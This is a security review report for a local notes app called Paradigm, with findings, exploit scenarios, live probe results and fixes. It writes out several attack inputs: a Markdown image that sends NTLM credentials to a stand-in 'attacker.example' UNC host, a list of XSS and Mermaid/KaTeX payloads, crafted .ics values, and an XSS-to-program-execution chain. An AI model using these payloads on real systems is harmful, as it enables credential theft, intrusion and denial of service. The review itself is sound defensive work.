# Paradigm security review, 2026-12-06

Spec: `docs/features/095-security-review.md`. Architecture mode, for the whole running app, with
live probes against a throwaway instance. This is the first pass. The second, independent pass
(`reviewer-rules` in security focus) is run separately and is not part of this file.

## Scope

In scope: `paradigm/`, `static/` (vendored KaTeX 0.19.1 and Mermaid 12.3.0 included, as wired in),
`paradigm.py` and `paradigm.pyw`. Out of scope: `tools/`, hooks and CI.

Areas covered (the spec's list), with where each one is discussed:

| Area | Where |
|---|---|
| Host, Origin and Sec-Fetch checks, DNS rebinding | Probes P1–P5; Sound 1–3; SEC-001, SEC-002 |
| CSP and the diagram-frame exception | Probes P6, P9; Sound 4–5; SEC-009 |
| Markdown renderer (links, images, scheme allowlist, mentions, callouts) | Probe P8; Sound 6; SEC-001, SEC-002 |
| KaTeX and Mermaid output (SVG insert) | Probe P8; Sound 7–8; SEC-010, SEC-011 |
| Image upload (decoding, size, MIME, nosniff) | Probe P7; Sound 9; SEC-006 |
| Linked folders and files (traversal, OS open, native dialog) | Probe P11; Sound 10–11; SEC-001, SEC-003, SEC-004 |
| .msg and .ics parsers (malformed input, size, bombs) | Probe P10; Sound 12; SEC-005 |
| Export (its own CSP) | Probe P9; Sound 13 |
| Event streams and the beacon (DoS) | Probes P4, P12; SEC-002, SEC-012 |
| SQLite data folder (file permissions) | Probe P13; SEC-007 |
| BroadcastChannel and postMessage | Sound 14 |
| Launcher and windowless launch | Sound 15; SEC-008 |

## Threat model

**Assets.** The notes database (`<data>/paradigm.db`, colleagues' names, emails, meetings, work
notes), saved `.msg` files (`<data>/emails/`), the log, and the user's Windows account. The
server runs with the user's full rights, so the account matters most: the server can read any
file, contact any network path and launch programs (`os.startfile`).

**Actors.**
1. *Any web page open in the same browser.* It can send requests to `127.0.0.1:PORT`. It can
   point its own DNS name at 127.0.0.1 (rebinding), open Paradigm in a window it controls, and
   start downloads into the Downloads folder.
2. *Whoever authors content that ends up in a note.* That covers text pasted from the web or
   email, an Outlook invite (`.ics` import: the title, location and description become the
   meeting and its agenda), a `.msg` attached to a task, and files in a linked OneDrive folder.
   Such content is rendered in the app's own origin, so anything it can make the page do is
   same-origin and passes the CSRF check.
3. *Malformed import files*: a crafted `.ics`, `.msg` or image.
4. *Other local programs and accounts* (minor: the main machine is a single-user work PC).

**Trust boundaries.**
- B1: browser to server (HTTP on loopback). The Host allowlist and the Origin/Sec-Fetch check run
  in `paradigm/web/security.py`.
- B2: note content to the rendered DOM (Markdown renderer, KaTeX, Mermaid in its frame, the SVG
  insert helper, export).
- B3: the server to the operating system: the file system (linked folders, browse, attach), the
  OS "open" handler, the tkinter child process.
- B4: import files to the parsers (`calendar/ics.py`, `files/msg_reader.py`, `images/formats.py`).
- B5: between the app's own windows (BroadcastChannel, the diagram frame's postMessage).

STRIDE in short: **spoofing** (rebinding, foreign origin) is handled at B1. **Tampering**
(CSRF) is handled at B1 for cross-site callers, but not for same-origin requests that note
content triggers (SEC-001, SEC-002). **Repudiation**: refusals are logged. **Information
disclosure**: CORP, nosniff and the Host check hold, but a UNC path leaks credentials
(SEC-001). **Denial of service**: stream and connection exhaustion from note content (SEC-002),
parser crashes (SEC-005). **Elevation**: same-origin script reaches `os.startfile` on any file
(SEC-003).

## Findings

Severity is for this system as used: a single-user Windows work PC. A finding marked "needs
same-origin script" assumes an XSS that this review did **not** find; it is defence in depth.

### SEC-001 [high] Note content makes the server touch any path, including UNC shares (Windows credential leak)

- **Where:** `static/js/markdown/urls.js:34-45` (`safeImageUrl` passes any relative URL),
  `static/js/markdown/render-inline.js:65-71`; `paradigm/web/security.py:65-78` (same-origin
  requests pass whatever kind of request they are); `paradigm/api/files.py:60-68` and
  `paradigm/files/folders.py:43-53` (`browse` with `?path=` checks `Path(...).is_dir()` on any
  absolute path, UNC included). Also reachable through Mermaid HTML labels, which keep
  `<img src>` (Probe P8), and through CSS `url()` in a diagram's `themeCSS`.
- **Exploit:** an attacker sends an Outlook invite whose description holds
  `![](/api/folders/browse?path=%5C%5Cattacker.example%5Cs)`. The user imports the week's `.ics`
  and the description becomes the meeting's agenda. When the agenda shows rendered (the Live
  page renders agendas), the browser requests `/api/folders/browse?path=\\attacker.example\s`.
  The request is same-origin, so the CSRF check passes. On Windows,
  `PureWindowsPath(r"\\attacker.example\s").is_absolute()` is True, so `clean_folder` calls
  `is_dir()`, and Windows connects to the host over SMB (or WebDAV, `\\host@SSL\...`). It
  authenticates with the user's NTLM credentials, which can be cracked offline or relayed.
  Pasted text works the same way. No click is needed. It depends on the host being reachable
  (port 445, or the WebClient service for WebDAV). Probe P12 confirmed the request leaves the
  page and reaches `clean_folder`. On macOS the UNC form is not absolute, so it got a 400; the
  Windows half follows from reading the code and `PureWindowsPath`.
- **Required control:**
  1. Server: for `/api/` requests, refuse any `Sec-Fetch-Dest` other than `empty` (fetch, XHR,
     EventSource and beacon all send `empty`). Only `GET /api/image` may also take `image` (and
     `document` for "open in tab"). Then no `<img>`, CSS or navigation can reach a JSON route.
  2. Renderer: an image may be `http(s):` (the CSP still blocks it) or exactly
     `/api/image?id=N`. Any other relative image URL shows only its alt text.
  3. `clean_folder` / `clean_file`: refuse UNC and device paths (`\\server\...`, `//server/...`,
     `\\?\`, `\\.\`), and confine `browse` to the OneDrive roots and linked folders (see SEC-004).
- **Test:** a Python test sends `GET /api/folders/browse?path=x` with `Sec-Fetch-Dest: image`
  and gets 403. A test for `clean_folder(r"\\host\share")` expects `BadFolder` without touching
  the path (use a patched `Path.is_dir` that fails the test if called). A JS test checks that
  `![](/api/notes)` renders as alt text and `![](/api/image?id=3)` as an `<img>`.

### SEC-002 [medium] Note content can freeze the app by holding event streams open as images

- **Where:** `static/js/markdown/urls.js:34-45`; `paradigm/api/session.py:52-64`
  (`/api/events` answers any same-origin GET, whatever kind of request it is);
  `paradigm/web/security.py:65-78`.
- **Exploit:** a note or imported agenda holds `![](/api/events?tab=a) ![](/api/events?tab=b)`
  (and so on). Each `<img>` opens a Server-Sent Events stream that never ends. Chrome allows 6
  connections per host, so once 6 are held every fetch the app makes waits in a queue,
  including saves. The note window shares the same pool. With 50 images, the app's own stream
  gets 503 (`max_streams`), and its "Paradigm has stopped" banner shows. Probe P12: with
  8 such images on an area's dashboard, `fetch("/api/ping")` was still pending after 8 s. If the
  note is the one the main window opens on, the app freezes again at every start, until the
  text is removed some other way.
- **Required control:** the same as SEC-001 (1) and (2). Also: `/api/events` refuses a request
  unless `Sec-Fetch-Dest` is `empty` (or absent, for local tools).
- **Test:** a Python test sends `GET /api/events?tab=x` with `Sec-Fetch-Dest: image` and gets
  403 without taking a stream slot. A browser check renders a note with 8 such images and
  `/api/ping` still answers within 1 s.

### SEC-003 [medium] Same-origin script can run any program: any folder can be linked, and any file in it opened with the OS (needs same-origin script)

- **Where:** `paradigm/files/folders.py:43-53` (`clean_folder` accepts any existing folder) and
  `:175-185` (`open_file`: `os.startfile` / `open` / `xdg-open`, whatever the file type);
  `paradigm/db/files_repo.py:78-88` (`link_folder`) and `:226-232` (`open`);
  `paradigm/api/files.py:89-111`.
- **Exploit:** this needs script in Paradigm's origin. None was found, but Mermaid's large
  parser and DOMPurify surface has had several XSS advisories (vendor-audit.md). With it:
  (1) a hostile page has already started a download of `invoice.hta` or `.lnk` into Downloads;
  (2) the script posts `/api/folder/link {note_id: <any hub>, path: "C:\\Users\\<u>\\Downloads"}`;
  (3) it reads the file's id from the scan; (4) it posts `/api/file/open {id}`, and Windows runs
  it. Any XSS becomes code execution on the work PC. Probe P11 linked an arbitrary folder outside
  the OneDrive roots, and its listing included an executable `run-me.command`. The probe stopped
  before calling open, so nothing was run.
- **Required control:** `open_file` refuses executable and script types: take an allowlist of
  document types (Office, PDF, images, text, `.msg`, `.eml`, `.csv`, `.zip`), or at least deny
  `.exe .com .bat .cmd .ps1 .psm1 .vbs .vbe .js .jse .wsf .wsh .hta .msi .msp .scr .cpl .lnk .url
  .reg .jar .appref-ms .application .command .app .sh`. `link_folder` and `attach_path` take only
  folders under `onedrive_roots()` (resolved, no UNC; SEC-001 (3)).
- **Test:** `open_file(Path("x.exe"))` and `x.LNK` raise `BadFolder` and the runner is never
  called. `link_folder` with a folder outside the roots returns 400.

### SEC-004 [low] The folder browser lists any folder on the computer

- **Where:** `paradigm/api/files.py:60-68`, `paradigm/files/folders.py:72-92`. The module's
  docstring says "Only paths inside a linked folder are ever listed or opened", but `browse`
  takes any absolute path.
- **Exploit:** needs same-origin script (or SEC-001 for the side effect). The script can read
  the names, sizes and dates of files anywhere: Probe P11 listed `/etc`.
- **Required control:** `browse` refuses a path that is not under one of `onedrive_roots()`
  (after `resolve()`); `parent` already stops at a root.
- **Test:** `GET /api/folders/browse?path=<a temp folder outside the roots>` gives 400.

### SEC-005 [low] Crafted .ics dates crash the import (500), and the import's size cap is not the one in force

- **Where:** `paradigm/calendar/ics.py:221-227` (`_duration`: `timedelta(weeks=99999999999)`
  raises `OverflowError`), `:192-210` (`_when` near year 1 or 9999, then adding a duration);
  `paradigm/api/calendar.py:38-43`. Also `paradigm/db/import_repo.py:27` (`MAX_FILE_BYTES` =
  20 MB), which never applies, since `paradigm/web/handler.py:16` caps every route at 8 MB.
- **Exploit:** one event in an invite with `DURATION:P99999999999W` or
  `DTSTART:99991231T230000` + `DURATION:P2D` makes the whole week's import fail with
  "internal error" (Probe P10). Nothing is half-written: the transaction never starts.
- **Required control:** `read_calendar` catches `OverflowError`/`ValueError` per event and
  counts that event as skipped. Make the two caps match: either give the route `max_body=MAX_FILE_BYTES`
  or drop the 20 MB constant.
- **Test:** the two probe files import with `skipped: 1` and status 200.

### SEC-006 [low] Image upload accepts any stated size (decompression bomb in the browser)

- **Where:** `paradigm/images/formats.py:28-42`.
- **Exploit:** a PNG whose header says 100000 x 100000 px is stored and served (Probe P7). A
  real bomb (a few MB that decode to gigabytes) would exhaust the tab's memory every time the
  note is shown. The user has to paste it in, so this is mainly an accident guard.
- **Required control:** refuse images over a pixel budget (for example width or height over
  20000, or more than 50 megapixels) with `BadImage`.
- **Test:** `identify(png(100000, 100000))` raises `BadImage`.

### SEC-007 [low] The data folder and database are readable by other accounts on macOS and Linux

- **Where:** `paradigm/db/connection.py:37-39`, `paradigm/logging_setup.py:11`,
  `paradigm/db/emails_repo.py:131-135`. Made with the default umask: Probe P13 found `drwxr-xr-x`
  on the folder and `-rw-r--r--` on `paradigm.db`, `-wal` and `paradigm.log`.
- **Exploit:** another local account on a shared Mac or Linux machine reads the notes. On
  Windows the folder takes the user profile's ACL, which is private, so the main machine is not
  affected.
- **Required control:** on POSIX, `mkdir(mode=0o700)` for the data folder (and `chmod` an
  existing one), and `os.umask(0o077)` before the database and log are opened.
- **Test:** on POSIX, after `open_database` the folder is mode 0700 and the db 0600.

### SEC-008 [low] Any local program or account can use the API; a squatter can take the port

- **Where:** `paradigm/web/security.py:12-13` (a request with no `Origin` and no `Sec-Fetch-Site`
  is accepted); `paradigm/instance.py:38-39`.
- **Exploit:** on a multi-session Windows host (Remote Desktop Services), loopback is shared by
  all sessions, so another user can read `/api/notes`. A program that answers `/api/ping` with
  `{"app": "paradigm"}` on 8765 before Paradigm starts gets the browser sent to it. This is
  out of the main threat model (same machine, same user), so it is noted for completeness.
- **Required control (optional):** a random per-launch token, handed to the browser in the
  launch URL and kept in a `SameSite=Strict; HttpOnly` cookie, required on `/api/`.
- **Test:** an `/api/notes` request without the cookie gets 403.

### SEC-009 [low] No Cross-Origin-Opener-Policy

- **Where:** `paradigm/web/security.py:24-35`.
- **Exploit:** a hostile page that opens Paradigm with `window.open` keeps a handle to it: it
  can navigate it later, count its frames and time its loads. URL flags only switch views
  (checked: `static/js/notes/app.js:459-524`), so the impact is small.
- **Required control:** add `Cross-Origin-Opener-Policy: same-origin` to `SECURITY_HEADERS`.
  The note window and the main window are same-origin and keep their references; check
  `showMainWindow` and `openNoteWindow` in a real browser.
- **Test:** a header test, plus the browser check that `o` still opens the note window and the
  main window comes back.

### SEC-010 [info] A diagram's `%%{init}%%` can set `themeCSS`, which is adopted into the main document

- **Where:** `static/js/diagrams/frame-main.js:18` (only `securityLevel` and `startOnLoad` are
  forced); `static/js/diagrams/insert-svg.js:85-92`, `:53-78`.
- **Detail:** `themeCSS` is not one of Mermaid's `secure` keys. Probe P8 confirmed that
  `body{background:red}` reached `document.adoptedStyleSheets`, but scoped as
  `#pd-mermaid-1-p1 body {...}`. Probe P9 tried `&,`, `:root,`, `@media`, `@import`,
  unbalanced braces and bare declarations, and none escaped the diagram's id. It is still a
  same-origin `url()` source (SEC-001, SEC-002).
- **Suggested control:** initialise with
  `secure: [...defaults, "themeCSS", "themeVariables", "fontFamily", "altFontFamily"]`, so
  only the app's own config sets them.

### SEC-011 [info] Mermaid HTML labels keep `<img>` with a same-origin `src`

- **Where:** Mermaid's DOMPurify settings; `static/js/diagrams/insert-svg.js:38-46`
  (`cleanSvg` drops scripts, `on*` and unsafe links, but not images).
- **Detail:** `A["<img src=x onerror=...>"]` renders `<img src="x">` without the handler (Probe
  P8). External URLs are blocked by the CSP, and `:export` swaps the image for text. Same-origin
  URLs load, which is one more way into SEC-001 and SEC-002; the server-side control there
  covers it.

### SEC-012 [info] Local resource limits

- **Where:** `paradigm/web/handler.py:20-23` (no socket timeout), `paradigm/web/handler.py:40`
  plus `paradigm/logging_setup.py:24-26`, and the diagram frame
  (`static/js/diagrams/frame-client.js`).
- **Detail:** a local client that sends headers slowly holds a thread (browsers cannot). A
  hostile page can make refused requests at will. Each one logs a WARNING, and rotation (1 MB x 2)
  caps the disk use but can push earlier entries out. The diagram frame is same-origin, so it
  shares the page's thread: the 20 s timeout frees the queue but not the CPU while Mermaid is
  busy. `maxTextSize` 20,000 and `maxEdges` 500 bound this.
- **Suggested control:** `RequestHandler.timeout = 30`. Log at most one refusal line per reason
  per minute.

### SEC-013 [medium] A crafted .msg can make the server use huge amounts of memory while it holds the database lock (second pass)

- **Where:** `paradigm/files/msg_reader.py:211-229` (`root_streams`), `:189-199` (`_big_stream`);
  `paradigm/db/emails_repo.py:69-75` (`read_msg` runs inside `self._db.transaction()`).
- **Detail:** each sector chain is checked for loops on its own. But up to
  `MAX_DIRECTORY_ENTRIES` (20,000) root streams can all point at the same chain of about 27 MB,
  each with its own name and a size above the cutoff. Each is read into its own bytes object,
  hundreds of GB in all. The parse runs inside the database transaction, so every other request
  waits.
- **Scenario:** a hostile `.msg` arrives as an email attachment, and the user drops it on a
  task. The server swaps or hits MemoryError (a 500), and the app freezes until then. P10's
  crafted files tested loops and header sizes, not shared chains.
- **Suggested control:** cap the bytes read across all streams (for example at `len(data)`),
  or read only the subject, sender and properties streams. Parse before opening the
  transaction.

### SEC-014 [low] .ics line unfolding is quadratic (second pass)

- **Where:** `paradigm/calendar/ics.py:57-65` (`lines[-1] += raw[1:]`).
- **Detail:** a long logical line made of many continuation lines copies the whole string each
  time. Measured: 200k folds take 0.3 s, 400k 1.0 s and 800k 4.2 s. The 8 MB body cap allows
  about 2.7M folds, roughly 45 s or more of one CPU. It runs outside the database lock.
- **Suggested control:** collect the pieces in a list and `"".join` them, or cap the length of
  a logical line.

### Second pass (independent)
A second reviewer (`reviewer-rules`) read the whole app without seeing this report. It agreed
on:
- SEC-001's UNC paths, wherever a request path is checked: `clean_folder`, `clean_file`,
  browse, and every later scan of a linked UNC folder;
- SEC-003 and SEC-004;
- the uncaught `.ics` values in SEC-005: an overflowing `DURATION`, and an RRULE in year 9999;
- SEC-010's diagram CSS. It also notes that `cleanSvg` keeps `foreignObject`, `animate`/`set`
  and `<use>`/`<image href>`. CSP still blocks script and outside loads.

It added SEC-013 and SEC-014, and one info finding: Safari before 16.4 sends no
`Sec-Fetch-Site`, so cross-site `<img>` GETs to `/api/` are answered. They can't be read
(CORP, `nosniff`, JSON), and no GET changes data. Its list of rules that held matches "What's
already sound".

## Probes

Instance: `python3 tools/browser_drive.py start` (temp data folder, headless Chrome), filled by
`tools/demo_data.py` (Acme and Northwind sample data). App on `127.0.0.1:55992`. Requests were
sent with Python `http.client`, so the Host and other headers were exact. Browser probes used
`browser_drive eval` on the app's own page under its real CSP. The instance was stopped at the
end with `browser_drive stop` (the folder was deleted). `~/paradigm-notes` was never touched.

### P1. Host header (DNS rebinding)

| Request | Response |
|---|---|
| `GET /api/ping`, `Host: 127.0.0.1:55992` (baseline) | `200 {"app": "paradigm", "version": "0.1.0"}` |
| `GET /api/notes`, `Host: attacker.example:55992` | `403 {"error": "forbidden"}` |
| `GET /` (static), `Host: attacker.example:55992` | `403` |
| `GET /api/ping`, `Host: 127.0.0.1` (no port) | `403` |
| `GET /api/ping`, `Host: 127.0.0.1:80` | `403` |
| `GET /api/ping`, no Host | `403` |
| `GET /api/ping`, `Host: [::1]:55992` | `403` |

### P2. `paradigm.localhost` vs `evil.localhost`

| Request | Response |
|---|---|
| `GET /api/ping`, `Host: paradigm.localhost:55992` | `200` |
| `GET /api/ping`, `Host: PARADIGM.LOCALHOST:55992` | `200` (case-folded, as intended) |
| `GET /api/notes`, `Host: evil.localhost:55992` | `403` |
| `GET /api/ping`, `Host: paradigm.localhost.:55992` (trailing dot) | `403` |
| `POST /api/note/create`, `Origin: http://evil.localhost:55992` | `403` |

### P3. Foreign Origin and `Sec-Fetch-Site`

| Request | Response |
|---|---|
| `POST /api/note/create`, `Origin: https://attacker.example`, `Content-Type: text/plain`, body `{"title": "Probe CSRF"}` | `403` |
| same, `Origin: http://localhost:3000` (another local port) | `403` |
| `POST /api/note/create`, `Sec-Fetch-Site: cross-site`, no Origin | `403` |
| `GET /api/notes`, `Sec-Fetch-Site: same-site` | `403` |
| `GET /api/notes`, `Sec-Fetch-Site: cross-site` | `403` |
| `GET /index.html`, `Sec-Fetch-Site: cross-site` | `200` (static files are public, by design) |
| `GET /api/ping`, `Origin: http://paradigm.localhost:55992`, `Sec-Fetch-Site: same-origin` | `200` |

### P4. `Origin: null`

| Request | Response |
|---|---|
| `POST /api/note/create`, `Origin: null`, `Sec-Fetch-Site: cross-site` (sandboxed frame) | `403` |
| `POST /api/note/create`, `Origin: null`, no Sec-Fetch-Site | `403` |
| `GET /api/ping`, `Origin: null`, `Sec-Fetch-Site: same-origin` | `200` (the documented exception) |

**Real browser, cross-site page.** A test page was served from a second local port (its own
`http.server`, started and stopped by this review) and opened at `http://localhost:59320` and
`http://evil.localhost:59320`, aimed at `http://127.0.0.1:55992` and
`http://paradigm.localhost:55992`. It tried a no-cors `fetch` POST to `/api/note/create`, a
CORS `GET /api/notes`, `navigator.sendBeacon("/api/closing?tab=attacker")`, an
`<img src=/api/image?id=1>`, a `text/plain` form POST that builds JSON, and an `<iframe>` of
`/`. Results on both pairs: `noCorsPost: "Failed to fetch"`, `corsGet: "Failed to fetch"`,
`img: "error"`, and the iframe was blocked (`frameAccess: "null"`). The server log shows each one
refused: `Refused POST /api/note/create: Sec-Fetch-Site 'cross-site'`, the same for
`GET /api/notes`, `GET /api/image`, `POST /api/closing`, and the form POST. No "CSRF" note
exists afterwards. Chrome counts `evil.localhost` and `paradigm.localhost` as cross-site.

### P5. Body size

| Request | Response |
|---|---|
| `POST /api/note/create`, `Content-Length: 8000001`, no body sent | `413 {"error": "body too large or bad Content-Length"}`, connection closed before reading |
| `POST /api/note/create`, 8,000,001 bytes sent | `413` |
| `POST /api/note/create`, exactly 8,000,000 bytes of `x` | `400 {"error": "the body is not JSON"}` |
| `POST /api/note/create`, `Content-Length: -1` | `400` |
| `POST /api/task/email/upload?task=1`, `Content-Length: 31000000` | `413` (its own 30 MB cap) |
| `POST /api/calendar/upload`, `Content-Length: 9000000` | `413` (8 MB applies, not the repo's 20 MB: SEC-005) |
| `GET /..%2f..%2fparadigm%2fconfig.py`, `GET /%2e%2e/%2e%2e/etc/passwd` | `404` both |

### P6. Response headers

| Request | Headers |
|---|---|
| `GET /`, `GET /note.html` | `CSP: default-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`, `X-Frame-Options: DENY`, no COOP (SEC-009) |
| `GET /diagram-frame.html` and `?x=1` | the frame's CSP (`style-src 'self' 'unsafe-inline'`, `frame-ancestors 'self'`), `X-Frame-Options: SAMEORIGIN` |
| `GET /DIAGRAM-FRAME.HTML` (macOS file system is case-blind) | 200 with the **strict** headers (fails safe) |
| `GET //diagram-frame.html` | frame headers: the stdlib folds `//` to `/` before routing, so the path is exact |

### P7. Image upload of SVG and HTML bytes

| Request (`POST /api/image/upload?note=31`) | Response |
|---|---|
| SVG with `onload` and `<script>`, `Content-Type: image/svg+xml` | `400 {"error": "not a PNG, JPEG, GIF or WebP image"}` |
| HTML with `<script>`, `Content-Type: text/html` | `400` (same) |
| the same HTML, `Content-Type: image/png` | `400` (the type comes from the magic bytes, not the header) |
| PNG header followed by HTML (polyglot) | `200 {"id": 1, "mime": "image/png", ...}`; `GET /api/image?id=1`: `Content-Type: image/png`, `nosniff`, strict CSP, `CORP: same-origin`, `Content-Disposition: inline` |
| PNG header stating 100000 x 100000 px | `200`, stored (SEC-006) |

### P8. A hostile note rendered (links, raw HTML, Mermaid, KaTeX)

The body of a sample project was set to the hostile text below. The app's own renderer
(`renderMarkdown` + `drawRendered`, the dashboard's path) put it into the main page under the real
CSP, with a `securitypolicyviolation` listener. Every payload set `window.__pwn` instead of
calling `alert`.

Input (excerpt):
```
[js link](javascript:window.__pwn='link')   [js tab](java<TAB>script:...)   [js upper](JaVaScRiPt:...)
[data link](data:text/html,<script>alert(1)</script>)   [vbscript](vbscript:msgbox(1))
[entity](&#106;avascript:...)   <javascript:...>   [backslash](\\attacker.example/x)
<img src=x onerror="..."> <script>...</script> <a href="javascript:...">raw a</a>
![img js](javascript:...) ![img ext](https://attacker.example/x.png) ![own api](/api/notes)
[[Probe" onmouseover="..."]]  @Ada"onmouseover="..."
> [!note" onclick="..."] Callout title <img src=x onerror=alert(1)>
```js"><img src=x onerror="...">
$\href{javascript:...}{click me}$ $\url{javascript:alert(1)}$ $\htmlId{pwn}{x}$
$\includegraphics[height=1em]{/api/notes}$   $$\def\a{\a\a}\a$$
```mermaid  %%{init: {"securityLevel": "loose", "startOnLoad": true, "themeCSS": "body{background:red !important} ..."}}%%
  flowchart: A["<img src=x onerror=...>"] --> B["<a href='javascript:...'>c</a>"]; click A "javascript:..."; click B call alert(1)
```mermaid  sequenceDiagram: link A: Evil @ javascript:...; A->>A: hi <script>...</script>
```

Result:
- `window.__pwn` stayed `null`; no `on*` attribute anywhere in the output; no `<script>`.
- Links 1–5 and 7 rendered as text only. `[entity]` became `href="&#106;avascript:..."`, a
  literal relative URL with a `#` fragment (harmless). `[backslash]` became `%5Cattacker.example/x`
  (relative).
- Raw HTML was shown as text. The callout's type and the code fence's language were escaped
  (`class="language-js&quot;&gt;&lt;img"`).
- Images: `https://attacker.example/x.png` was **blocked by the CSP** (the only violation:
  `img-src https://attacker.example/x.png`). `/api/notes` was requested same-origin (SEC-001).
- KaTeX: `\href`, `\url`, `\htmlId` and `\includegraphics` drew with no `<a>`, `<img>` or `id`
  (trust off). `\def\a{\a\a}\a` stopped at "Too many expansions" (`maxExpand`).
- Mermaid: both diagrams drew. Every `<a>` lost its `href` (`click ... "javascript:"`, the
  sequence `link`, the label `<a>`). The label `<img src=x onerror>` kept `<img src="x">`
  without the handler (SEC-011). The sequence `<script>` showed as text. The `loose` level in
  `init` was ignored. `themeCSS` arrived in `document.adoptedStyleSheets` as
  `#pd-mermaid-1-p1 body { background: red !important; }`, and `body` stayed
  `rgb(236, 239, 244)` (SEC-010).
- The same note in the note window (`/note.html?note=13`) shows the source in `<pd-editor>`
  as highlighted text spans only.

### P9. Mermaid `themeCSS` escape attempts, and :export

- Five diagrams, each with one `themeCSS`: `&, html body{...}`, `@media all{html body{...}}`,
  `:root, body{...}`, `@import url(/api/notes);`, `} body{color:red} x{`. All five drew. Every
  adopted rule was prefixed by its diagram's id (`#pd-mermaid-2-p2 html body`,
  `@media all { #pd-mermaid-2-p2 html body ... }`). `@import` and the unbalanced one were
  dropped. `body` kept its colour and outline. A bare
  `position:fixed;...;width:100vw;height:100vh` left the SVG `position: static` (no overlay).
- `:export` of the hostile note (`exportNote` with the app's tree): the file's
  `<meta http-equiv="Content-Security-Policy">` is
  `default-src 'none'; img-src data:; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'`.
  It has 0 `<script>`, 0 `on*` and no `javascript:` in any attribute. Its `<img>` count is 0
  (outside images became `[image: ...]` links, and the label image became text). The only
  `href`s were the harmless relative `&#106;...`, `%5Cattacker.example/x` and the external image
  link.

### P10. Malformed .ics and .msg

| Request | Response |
|---|---|
| `POST /api/calendar/upload`, one event with `DURATION:P99999999999W` | `500 {"error": "internal error"}` (SEC-005) |
| one event `DTSTART:99991231T230000`, `DURATION:P2D` | `500` (SEC-005) |
| event with `SUMMARY:Probe <img src=x onerror=alert(1)>`, `LOCATION:javascript:alert(1) https://attacker.example/teams.microsoft.com/l/meetup-join/x`, `DESCRIPTION:[click](javascript:alert(1)) <script>..</script>\nhttps://teams.microsoft.com/l/meetup-join/abc"onclick=alert(1)` | `200`, `to_file: 1`. Stored `join_url` is `https://teams.microsoft.com/l/meetup-join/abc` (the `"` and everything after it are cut off; the attacker's host never matched). The title showed as text in the Week page's To file list (`SPAN.cal-file__title`, no `<img>`). The agenda keeps the Markdown, which renders safely, except for the SEC-001 and SEC-002 image forms |
| HTML bytes as `.ics` | `400 {"error": "This is not a calendar file (.ics)"}` |
| 400,000 nested `BEGIN:X` lines (3.6 MB) | `200` in well under a second, nothing imported |
| `POST /api/task/email/upload?task=6&name=loop.msg`: a compound file whose FAT chains sector 0 to itself | `400 {"error": "not an Outlook message (.msg)"}` |
| `.msg` whose header lists 16 M FAT sectors in a 1.5 KB file | `400` (same) |
| HTML bytes, `name=..%2F..%2Fevil.msg` | `400` (and the name is cut to its last part, `emails_repo.clean_file_name`; the file on disk is always `<task>/<id>.msg`) |

### P11. Linked folders

| Request | Response |
|---|---|
| `GET /api/folders/browse` | roots: `["/Users/<user>"]` (no OneDrive on the probe Mac, so home) |
| `GET /api/folders/browse?path=/etc` | `200`, lists `/private/etc/...` (SEC-004) |
| `POST /api/folder/link {"note_id": 13, "path": "<scratch folder outside the roots>"}` | `200`, `added: 2`: `report.xlsx` and the executable `run-me.command` (SEC-003). `/api/file/open` was **not** called |
| `POST /api/file/open {"id": 1}`, `Origin: https://attacker.example` | `403` |
| `POST /api/file/open {"id": 1}`, `Sec-Fetch-Site: cross-site` | `403` |

### P12. Note content making same-origin requests

- An area's text was set to `![](/api/folders/browse?path=%5C%5Cprobe-unc-host%5Cshare)` and
  `![](/api/folders/browse?path=<scratch folder>)`, and `/?note=12` was opened. The page held
  both `<img>`s, and the server log recorded
  `"GET /api/folders/browse?path=%5C%5Cprobe-unc-host%5Cshare HTTP/1.1" 400` and
  `"GET /api/folders/browse?path=<scratch folder> HTTP/1.1" 200`. Note content drives a
  server-side file-system call on a path it chooses (SEC-001). It is a 400 on macOS only
  because a UNC path is not absolute there.
- Another area's text was set to 8 images `![](/api/events?tab=img0..7)` and `/?note=11` was
  opened. `fetch("/api/ping")` was **still pending after 8,000 ms** (SEC-002).

### P13. Data folder permissions (the throwaway folder)

`drwxr-xr-x` on the data folder; `-rw-r--r--` on `paradigm.db`, `paradigm.db-wal`,
`paradigm.db-shm` and `paradigm.log`, with umask `022` (SEC-007). The log held only request lines
and refusals; no note text or names (`grep` for the sample titles and names: 0 hits).

### Renderer timing (resource exhaustion)

`renderMarkdown` on: 50k `[`: 5 ms; 25k `*a`: 16 ms; 20k nested `>`: 0 ms; 2,000-deep nested
list: 221 ms; 50k backticks: 0 ms; 20k-cell table: 26 ms; 25k `[[`: 3 ms; 25k `@a`: 0 ms; 25k
`www.a.`: 1 ms. No super-linear case was found.

## What's already sound

1. **Host allowlist** (`security.py:57-69`): exact `host:port` for three names, case-folded.
   It stops rebinding (P1, P2) and applies to static files too.
2. **CSRF check** (`security.py:65-88`): `Sec-Fetch-Site` cross-site and same-site are refused,
   and so is any foreign `Origin`. `Origin: null` counts only with `same-origin`. Confirmed in a
   real browser from two other origins (P4). No GET route changes data (all 27 GET routes read
   only).
3. **Body caps** are checked from `Content-Length` before reading, refused requests are never
   read, and a bad length is refused (P5). Streams are capped at 50.
4. **CSP**: no inline script, no `eval`, no outside URLs, `object-src 'none'`, `base-uri 'none'`,
   `frame-ancestors 'none'` and `X-Frame-Options: DENY`, plus `nosniff`, `CORP: same-origin`
   and `Referrer-Policy: same-origin`. In P8 it caught the outside image.
5. **The diagram-frame exception** is matched on the exact path only. It allows inline
   styles, never scripts, and only our pages may frame it. Odd spellings get the strict
   headers (P6).
6. **The Markdown renderer** escapes every text and attribute (`escape.js`). URLs are
   percent-encoded before the scheme check (`urls.js`), so tab and newline tricks fail. Link
   schemes are limited to `http`/`https`/`mailto`, raw HTML shows as text, outside links get
   `noopener noreferrer`, and pathological inputs stay linear (P8, timing).
7. **KaTeX** runs with `trust: false`, `maxExpand: 1000`, `maxSize: 10`, a nesting cap of 100,
   `katex.render` only, and errors caught (P8).
8. **Mermaid** runs at `strict`, forced in the frame whatever config arrives, with
   `maxTextSize` and `maxEdges`. Its SVG is parsed inertly, and scripts, `on*` and unsafe links
   are removed. Styles go through the CSSOM and adopted sheets, not `innerHTML` (P8, P9).
9. **Images**: the type comes from the magic bytes (PNG, JPEG, GIF, WebP; never SVG) and is
   served with that MIME, `nosniff` and `CORP: same-origin`. A polyglot stays an image (P7).
   `GET /api/image` is behind the CSRF check, so other sites cannot load it (P4).
10. **Linked files**: `inside()` resolves the path and keeps it in its folder, `clean_file`
    refuses `..`, scans do not follow directory symlinks, and walks are capped (depth 8, 5,000
    files, 3,000 folders).
